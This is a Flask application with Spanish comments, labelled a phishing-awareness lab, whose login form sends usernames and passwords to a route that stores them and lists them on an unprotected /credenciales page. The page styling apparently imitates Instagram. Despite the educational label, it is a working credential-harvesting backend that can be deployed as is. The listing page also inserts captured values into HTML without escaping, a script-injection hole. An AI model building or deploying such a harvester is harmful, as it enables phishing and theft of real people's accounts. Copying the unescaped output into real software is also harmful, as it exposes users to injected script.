from flask import Flask, render_template, request
from datetime import datetime
from collections import deque

app = Flask(__name__)

# Almacenamos los datos en memoria (funciona perfecto en Render)
eventos = deque()
credenciales = deque()

def registrar_evento(tipo):
    fecha = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    eventos.appendleft((len(eventos) + 1, tipo, fecha))

def guardar_credenciales(usuario, contrasena):
    fecha = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    credenciales.appendleft((len(credenciales) + 1, usuario, contrasena, fecha))
    registrar_evento(f"Credenciales capturadas: {usuario}")


@app.route("/")
def inicio():
    return render_template("index.html")


@app.route("/inicio")
def pagina_inicio():
    return render_template("inicio.html")


@app.route("/simular", methods=["POST"])
def simular():
    usuario = request.form.get("usuario", "")
    contrasena = request.form.get("contrasena", "")
    guardar_credenciales(usuario, contrasena)
    registrar_evento("Simulación educativa iniciada")
    return render_template("resultado.html")


@app.route("/panel")
def panel():
    return render_template("panel.html", eventos=list(eventos), credenciales=list(credenciales))


@app.route("/credenciales")
def ver_credenciales():
    return f"""
    <html>
    <head>
        <meta charset='utf-8'>
        <title>Credenciales Recopiladas</title>
        <style>
            body {{ font-family: Arial; padding: 30px; background: #f5f5f5; }}
            h1 {{ text-align: center; color: #262626; }}
            table {{ border-collapse: collapse; width: 100%; max-width: 700px; margin: 20px auto; background: white; }}
            th, td {{ padding: 12px; text-align: left; border-bottom: 1px solid #ddd; }}
            th {{ background: #0095f6; color: white; }}
        </style>
    </head>
    <body>
        <h1>📋 Credenciales Recopiladas</h1>
        <table>
            <tr><th>ID</th><th>Usuario / Correo</th><th>Contraseña</th><th>Fecha y Hora</th></tr>
            {"".join(f"<tr><td>{c[0]}</td><td>{c[1]}</td><td>{c[2]}</td><td>{c[3]}</td></tr>" for c in credenciales) if credenciales else "<tr><td colspan='4' style='text-align:center'>No hay datos todavía. Prueba iniciar sesión.</td></tr>"}
        </table>
        <p style='text-align:center; margin-top:20px; color:#888; font-size:12px;'>⚠️ Los datos se reinician cuando se actualiza la página. Laboratorio educativo de concientización sobre phishing</p>
    </body>
    </html>
    """


if __name__ == "__main__":
    app.run(
        host="0.0.0.0",
        port=5000,
        debug=False
    )
    